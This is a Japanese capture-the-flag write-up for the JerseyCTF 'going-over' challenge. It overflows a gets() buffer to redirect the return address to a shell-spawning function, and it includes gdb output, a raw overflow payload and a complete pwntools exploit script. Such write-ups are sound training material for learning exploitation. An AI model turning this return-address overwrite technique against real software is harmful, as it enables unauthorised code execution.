

# リターンアドレスの書き換え
#pwn #pwnable

gets()を介して、リターンアドレスを書き換える問題。
シェルを呼び出す関数（grab_ledge()）が定義されているので、リターンアドレスをその関数にしたい。


```
gdb-peda$ pdisass grab_ledge
Dump of assembler code for function grab_ledge:
   0x00000000004011b6 <+0>:     endbr64 
   0x00000000004011ba <+4>:     push   rbp
```
grab_ledge()の先頭アドレスは0x00000000004011b6とわかる。


```abcdefghijklmnopqrstuvwxyz0123456789```を標準入力して、何バイトからリターンアドレスを書けばよいか見つける。

下記図のSaved Frame pointerは、レジスタでいうところのRBPに当たる。
つまり、RBPレジスタの次のレジスタに呼び出したい関数のリターンアドレスを書き換えればよい。

![[Pasted image 20220410163809.png]]
[引用元：A painter and a black cat](https://raintrees.net/projects/a-painter-and-a-black-cat/wiki/CTF_Pwn#vDSO-%E4%BB%AE%E6%83%B3-ELF-%E5%8B%95%E7%9A%84%E5%85%B1%E6%9C%89%E3%82%AA%E3%83%96%E3%82%B8%E3%82%A7%E3%82%AF%E3%83%88%E3%81%AE%E6%A6%82%E8%A6%81)


```
(gdb) run <<< $(echo -ne "abcdefghijklmnopqrstuvwxyz0123456789")
```

RBPはmnopqrstが格納されていることがわかるので、
その次の8バイト分にリターンアドレスが格納されていることになる。

![[Pasted image 20220410164553.png]]

grab_ledge()の先頭アドレスをリトルエンディアンで入力してあげればOK。
0x00000000004011b6 = \xb6\x11\x40\x00\x00\x00\x00\x00
```
$ run <<< $(echo -ne "abcdefghijklmnopqrst\xb6\x11\x40\x00\x00\x00\x00\x00")
```

# pythonスクリプト

```python
from pwn import *

def exploit(p, binf):
    flag_symbols = binf.symbols['grab_ledge'] + 1
    log.info("flag symbols: {}".format(hex(flag_symbols)))

    offset = 20 
    payload = b"A" * offset
    payload += pack(flag_symbols)

    log.info("payload: {}".format(payload))
    p.sendlineafter("it!!!", payload)

def main():
    context(arch="amd64", os="linux")

    if args["REMOTE"]:
        p = remote("0.cloud.chals.io", 10197)
    else:
        p = process("./going-over")
    
    binf = ELF("./going-over")
    exploit(p, binf)
    p.interactive()

if __name__ == "__main__":
    main()```


https://github.com/njitacm/jerseyctf-2022-challenges/tree/main/bin/going-over